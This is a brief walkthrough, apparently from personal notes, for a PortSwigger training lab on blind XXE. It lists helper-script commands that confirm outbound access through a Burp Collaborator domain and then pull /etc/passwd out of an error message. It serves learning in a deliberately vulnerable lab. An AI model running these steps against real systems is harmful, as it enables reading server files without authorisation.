# Exploiting blind XXE to retrieve data via error messages

https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages

## Exploit

1. `python -m lib.xxe.probe <lab-url>` — the response does not echo the file, so this is blind.
2. Copy a Burp Collaborator payload (Collaborator tab → "Copy to clipboard").
3. `python -m lib.xxe.probe <lab-url> --file http://<collaborator-domain>/` then "Poll now" — a DNS/HTTP hit confirms outbound is allowed.
4. `python -m lib.xxe.error <lab-url> <exploit-url>`
5. Read the `/etc/passwd` contents from the error message in the response.
